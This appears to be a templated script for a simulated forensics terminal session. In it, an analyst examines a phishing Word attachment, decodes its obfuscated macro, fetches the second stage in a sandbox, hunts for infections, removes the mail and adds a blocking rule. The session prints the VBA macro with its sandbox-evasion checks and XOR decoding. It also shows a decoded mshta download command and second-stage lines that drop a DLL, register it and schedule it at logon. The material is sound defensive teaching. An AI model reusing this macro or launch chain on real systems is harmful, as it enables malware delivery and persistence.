%title Word document
%about reading a malicious document without opening it
%group forensics
%let sha = hex 64
%let f = Order_@{int 10000 99000}.docm
%let k = int 11 90
%let url = @{badname}
%log attachment from the mail filter, "is this bad?"
%cd ~/lab/doc
$ mkdir -p lab/doc && cd $_ && mv ~/quarantine/@{f} . && sha256sum @{f}
@{sha}  @{f}
$ file @{f} && unzip -l @{f} | awk 'NR>3{print $1, $4}' | sort -rn | head -7
@{f}: Microsoft Word 2007+
@{int 60000 99000} word/media/image1.png
@{int 30000 50000} word/vbaProject.bin
@{int 20000 29000} word/styles.xml
@{int 4000 9000} word/document.xml
@{int 2000 3900} word/theme/theme1.xml
@{int 1000 1900} word/settings.xml
@{int 500 900} docProps/app.xml
%thought there is code in it. and one big picture
$ unzip -p @{f} word/media/image1.png | tesseract - - 2>/dev/null
%wait 2 4
This document was created in a newer version of Office.

To view the content, click "Enable Editing"
and then "Enable Content" in the yellow bar.
%thought the picture asks nicely to switch off the protection. never a good sign
$ unzip -p @{f} docProps/core.xml | xmllint --format - | grep -E 'creator|modified|created|revision'
  <dc:creator>Admin</dc:creator>
  <cp:revision>3</cp:revision>
  <dcterms:created xsi:type="dcterms:W3CDTF">@{ago 3d %Y-%m-%dT%H:%M:00Z}</dcterms:created>
  <dcterms:modified xsi:type="dcterms:W3CDTF">@{ago 3d %Y-%m-%dT%H:%M:00Z}</dcterms:modified>
$ olevba -a @{f}
%wait 1.5 3
olevba 0.60.2 on Python 3.14.0 - http://decalage.info/python/oletools
===============================================================================
FILE: @{f}
Type: OpenXML
+----------+--------------------+---------------------------------------------+
|Type      |Keyword             |Description                                  |
+----------+--------------------+---------------------------------------------+
|@{yellow AutoExec}  |Document_Open       |Runs when the Word document is opened        |
|@{red Suspicious}|Shell               |May run an executable file or a system       |
|          |                    |command                                      |
|@{red Suspicious}|CreateObject        |May create an OLE object                     |
|@{red Suspicious}|Chr                 |May attempt to obfuscate specific strings    |
|@{red Suspicious}|Xor                 |May attempt to obfuscate specific strings    |
|Suspicious|Hex Strings         |Hex-encoded strings were detected            |
+----------+--------------------+---------------------------------------------+

$ olevba -c --decode @{f} | grep -vE '^(olevba|=|FILE|Type|-)' | sed -n '1,44p'
%wait 1.5 3
VBA MACRO ThisDocument.cls
in file: word/vbaProject.bin - OLE stream: 'VBA/ThisDocument'
Private Sub Document_Open()
    If Application.RecentFiles.Count < 3 Then Exit Sub
    If InStr(1, Environ("USERDOMAIN"), "WORKGROUP") > 0 Then Exit Sub
    lineOne
End Sub

VBA MACRO Module1.bas
in file: word/vbaProject.bin - OLE stream: 'VBA/Module1'
Function q(s As String) As String
    Dim i As Integer
    For i = 1 To Len(s) Step 2
        q = q & Chr(CInt("&H" & Mid(s, i, 2)) Xor (@{k} + (i \ 2) Mod 7))
    Next
End Function

Sub lineOne()
    Dim a, b
    Set a = CreateObject(q(ActiveDocument.Variables("t1").Value))
    b = q(ActiveDocument.Variables("t2").Value)
    a.Run b, 0, False
End Sub

%thought first it looks where it is: fewer than three recent files, no domain, then it plays innocent. that fools a sandbox
%thought the real text is not in the code. it is in document variables
$ unzip -p @{f} word/settings.xml | grep -oE '<w:docVar [^>]+>' | cut -c1-110
<w:docVar w:name="t1" w:val="@{hex 26}"/>
<w:docVar w:name="t2" w:val="@{hex 64}
%vim decode.py
"""Undo the xor of the macro. Nothing gets executed here."""
import re
import sys
import zipfile

KEY = @{k}
xml = zipfile.ZipFile(sys.argv[1]).read("word/settings.xml").decode()
for name, val in re.findall(r'<w:docVar w:name="(\w+)" w:val="([0-9a-f]+)"', xml):
    data = bytes.fromhex(val)
    text = "".join(chr(b ^ (KEY + i % 7)) for i, b in enumerate(data))
    # make addresses harmless before they are on a screen or in a mail
    print(name, "=", text.replace("http", "hxxp").replace(".example", "[.]example"))
%end
$ python3 decode.py @{f}
%wait .1 .3
t1 = WScript.Shell
t2 = mshta hxxps://@{pick cdn;static;files}[.]example/@{hex 6}/order.hta
%thought mshta: a windows program that nobody uses, except for this
%thought the address: is it still up? not from here. ask the sandbox line
$ ssh sandbox.@{dom} "fetch --via research --ua ie11 --no-run 'https://@{url}/@{hex 6}/order.hta'"
%wait 6 14
status   200
type     application/hta
size     @{int 9000 30000}
sha256   @{hex 64}
saved    /srv/samples/@{hex 8}
note     second request gives 404. they serve every address only once
%thought once per visitor. so researchers find nothing. we have it, now read it
$ ssh sandbox.@{dom} "cat /srv/samples/latest | tr ';' '\n' | grep -oE '(CreateObject|Create|Run|Exec|SaveToFile|schtasks)[^)]{0,60}' | head"
%wait .8 1.8
CreateObject("MSXML2.XMLHTTP.6.0"
CreateObject("ADODB.Stream"
SaveToFile p & "\OneDriveSync.dll"
Run "regsvr32 /s " & p & "\OneDriveSync.dll"
schtasks /create /sc onlogon /tn "OneDrive Sync Helper"
%thought and that is where we can see it on a machine: a task called "OneDrive Sync Helper"
$ ssh mail01.@{dom} "sudo zgrep -hF '@{f}' /var/log/rspamd/*.log* | grep -oE 'rcpt=[^,]+|action=[a-z ]+' | paste - - | sort | uniq -c"
%wait 2 5
      1 rcpt=@{u2}@@{dom}	action=quarantine
      1 rcpt=@{u5}@@{dom}	action=quarantine
      1 rcpt=@{u8}@@{dom}	@{yellow action=no action}
%thought @{u8} did receive it. why
$ ssh edr.@{dom} "edrctl hunt --task 'OneDrive Sync Helper' --file OneDriveSync.dll --parent winword.exe --child mshta.exe --since 4d"
%wait 4 9
no results
%thought good. not opened, or stopped. take it out of the mailbox now
$ ssh mail01.@{dom} "sudo doveadm expunge -u @{u8} mailbox INBOX header Subject 'Order confirmation' && sudo doveadm search -u @{u8} mailbox '*' header Subject 'Order confirmation' | wc -l"
%wait 1 3
0
$ ssh mail01.@{dom} "grep -n -B1 -A3 '@{u8}' /etc/rspamd/local.d/settings.conf"
%wait .7 1.5
31-supplier_macros {
32:  rcpt = "@{u8}@@{dom}";
33-  apply { MACRO_ATTACHMENT = 0; }  # price lists of supplier, @{ago 400d %b %Y}
34-}
%vim iocs.csv
type,value,note
sha256,@{sha},@{f}
domain,@{url},serves every file only once
filename,OneDriveSync.dll,in the user's AppData
task,OneDrive Sync Helper,starts at logon
parent-child,winword.exe > mshta.exe,should never happen here
%end
$ scp iocs.csv edr.@{dom}:import/ && ssh edr.@{dom} 'edrctl rule add --name office-starts-mshta --parent winword.exe,excel.exe --child mshta.exe,regsvr32.exe,wscript.exe --action block'
%wait 2 4
iocs.csv                                      100%  @{int 280 420}     1.@{int 1 9}MB/s   00:00
rule office-starts-mshta: active on @{int 200 900} hosts
%notes
yes, this is bad. macro -> mshta -> dll that starts at logon. nobody ran it
two in quarantine, one got through at @{u8} because of an old exception. removed from the mailbox
new rule: office programs may not start mshta and friends, on all machines
exception for the price lists: only for that one sender from now on
%end
%shownotes
